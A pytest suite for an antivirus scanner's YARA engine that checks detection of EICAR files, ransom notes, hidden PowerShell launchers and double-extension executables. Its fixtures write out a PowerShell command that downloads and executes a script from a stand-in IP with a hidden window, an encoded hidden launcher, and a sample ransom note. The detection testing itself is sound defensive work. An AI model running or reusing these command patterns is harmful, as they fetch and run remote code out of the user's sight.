"""Phase 3: YARA rules (suspicious != infected)."""
from __future__ import annotations

import base64
from pathlib import Path

import pytest

from doubaj.core.config import app_dir
from doubaj.core.models import ScanType, Severity, ThreatCategory, Verdict
from doubaj.detection.yara_engine import YaraEngine
from doubaj.scanner.scan_job import ScanJob
from tests.conftest import requires_clamd
from tests.eicar import EICAR

BUNDLED = app_dir() / "engines" / "yara-rules"


@pytest.fixture(scope="module")
def engine() -> YaraEngine:
    e = YaraEngine([BUNDLED])
    rep = e.load()
    assert rep.ok and not rep.failed, rep.failed
    return e


def _w(tmp_path: Path, name: str, data: bytes | str) -> Path:
    p = tmp_path / name
    p.write_bytes(data.encode("utf-8") if isinstance(data, str) else data)
    return p


def rules_hit(engine, path) -> set[str]:
    return {m.rule for m in engine.match_file(str(path))}


def test_bundled_rules_load(engine):
    assert engine.rule_count == 5


def test_eicar_rule(engine, tmp_path):
    r = engine.scan_file(str(_w(tmp_path, "eicar.com", EICAR)))
    assert r.verdict == Verdict.SUSPICIOUS
    d = r.detections[0]
    assert d.engine == "YARA" and d.confirmed is False
    assert d.category == ThreatCategory.TEST_FILE and d.severity == Severity.INFO


def test_eicar_string_inside_big_text_is_not_matched(engine, tmp_path):
    # the string merely quoted in a document (e.g. this test suite) must not match
    p = _w(tmp_path, "article.txt", b"A" * 500 + EICAR + b"B" * 500)
    assert "EICAR_Test_File" not in rules_hit(engine, p)


RANSOM_NOTE = """!!! ATTENTION !!!
All your files are encrypted with RSA-2048.
To get the decryption key send 0.5 Bitcoin and contact us:
http://abcdefghijklmnopqrstuvwxyz234567abcdefghijklmnopqrstuv.onion
"""


def test_ransom_note(engine, tmp_path):
    assert "Ransomware_Note_Generic" in rules_hit(engine, _w(tmp_path, "README_DECRYPT.txt", RANSOM_NOTE))


def test_ransom_note_utf16(engine, tmp_path):
    p = _w(tmp_path, "HOW_TO_RECOVER.txt", RANSOM_NOTE.encode("utf-16-le"))
    assert "Ransomware_Note_Generic" in rules_hit(engine, p)


def test_article_about_ransomware_not_flagged(engine, tmp_path):
    txt = ("Les rançongiciels affichent souvent 'your files have been encrypted' et "
           "réclament du bitcoin. Ne payez jamais.")
    assert not rules_hit(engine, _w(tmp_path, "article.txt", txt))


def test_powershell_cradle(engine, tmp_path):
    ps = ("powershell -WindowStyle Hidden -ExecutionPolicy Bypass -c "
          "\"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\"")
    assert "PowerShell_Download_Execute" in rules_hit(engine, _w(tmp_path, "run.bat", ps))


def test_benign_powershell_download(engine, tmp_path):
    ps = "Invoke-WebRequest -Uri https://example.com/setup.msi -OutFile setup.msi\n"
    assert not rules_hit(engine, _w(tmp_path, "install.ps1", ps))


def test_encoded_hidden_launcher(engine, tmp_path):
    b64 = base64.b64encode("Write-Host 'hello from a test script, nothing more'".encode("utf-16-le")).decode()
    cmd = f"powershell.exe -nop -w hidden -enc {b64}"
    assert "PowerShell_Encoded_Hidden_Launcher" in rules_hit(engine, _w(tmp_path, "x.cmd", cmd))


def test_double_extension_exe(engine, tmp_path):
    pe = b"MZ" + b"\0" * 200
    assert "Executable_Double_Extension" in rules_hit(engine, _w(tmp_path, "facture.pdf.exe", pe))
    assert not rules_hit(engine, _w(tmp_path, "setup.exe", pe))
    assert not rules_hit(engine, _w(tmp_path, "notes.pdf.exe", b"not a PE file"))


def test_clean_files_no_match(engine, tmp_path):
    for i, data in enumerate([b"", b"\0" * 4096, "texte normal مرحبا".encode(), b"MZ" + b"\0" * 64]):
        assert engine.scan_file(str(_w(tmp_path, f"f{i}.bin", data))).verdict == Verdict.CLEAN


def test_broken_rule_file_is_isolated(tmp_path):
    rules = tmp_path / "rules"
    rules.mkdir()
    (rules / "good.yar").write_text('rule Good { strings: $a = "DOUBAJ-MARKER" condition: $a }')
    (rules / "bad.yar").write_text("rule Bad { condition: this is not yara }")
    (rules / "include.yar").write_text('include "/etc/passwd"\nrule X { condition: true }')
    e = YaraEngine([rules])
    rep = e.load()
    assert [Path(p).name for p in rep.loaded] == ["good.yar"]
    assert set(Path(p).name for p in rep.failed) == {"bad.yar", "include.yar"}
    assert e.scan_file(str(_w(tmp_path, "m.txt", "xx DOUBAJ-MARKER xx"))).verdict == Verdict.SUSPICIOUS


def test_custom_rule_metadata(tmp_path):
    rules = tmp_path / "r"
    rules.mkdir()
    (rules / "custom.yar").write_text(
        'rule Spy { meta: category = "spyware" severity = "high" description = "test" '
        'strings: $a = "GetAsyncKeyState" condition: $a }\n'
        'rule Weird { meta: category = "nonsense" severity = "???" strings: $a = "zzq" condition: $a }')
    e = YaraEngine([rules])
    e.load()
    r = e.scan_file(str(_w(tmp_path, "k.bin", "GetAsyncKeyState zzq")))
    cats = {d.name.split(".")[-1]: (d.category, d.severity) for d in r.detections}
    assert cats["Spy"] == (ThreatCategory.SPYWARE, Severity.HIGH)
    assert cats["Weird"] == (ThreatCategory.SUSPICIOUS, Severity.MEDIUM)


def test_missing_rule_dir_and_missing_file(tmp_path):
    e = YaraEngine([tmp_path / "absent"])
    assert not e.load().ok
    assert e.scan_file(str(tmp_path / "nope")).verdict == Verdict.ERROR


def test_large_file_skipped(tmp_path, engine):
    e = YaraEngine([BUNDLED], max_file_size_mb=1)
    e.load()
    p = tmp_path / "big.bin"
    with open(p, "wb") as f:
        f.seek(2 * 1024 * 1024)
        f.write(b"\0")
    assert e.scan_file(str(p)).verdict == Verdict.SKIPPED


@requires_clamd
def test_scan_job_clamav_plus_yara(clamd_server, engine, tmp_path):
    """ClamAV confirmed threat stays INFECTED; YARA-only hit is SUSPICIOUS."""
    _w(tmp_path, "eicar.com", EICAR)
    _w(tmp_path, "README_DECRYPT.txt", RANSOM_NOTE)
    _w(tmp_path, "normal.txt", "bonjour")
    s = ScanJob(clamd_server, ScanType.CUSTOM, [tmp_path],
                extra_detectors=[engine.as_detector()]).run()
    by_name = {Path(r.path).name: r for r in s.threats}
    assert set(by_name) == {"eicar.com", "README_DECRYPT.txt"}
    assert by_name["eicar.com"].verdict == Verdict.INFECTED
    assert by_name["eicar.com"].detections[0].engine == "ClamAV"
    assert by_name["README_DECRYPT.txt"].verdict == Verdict.SUSPICIOUS
    assert by_name["README_DECRYPT.txt"].detections[0].confirmed is False
    assert s.files_scanned == 3


def test_non_ascii_path(engine, tmp_path):
    d = tmp_path / "التنزيلات" / "Téléchargements"
    d.mkdir(parents=True)
    p = _w(d, "LISEZ_MOI_RANÇON.txt", RANSOM_NOTE)
    assert engine.scan_file(str(p)).verdict == Verdict.SUSPICIOUS
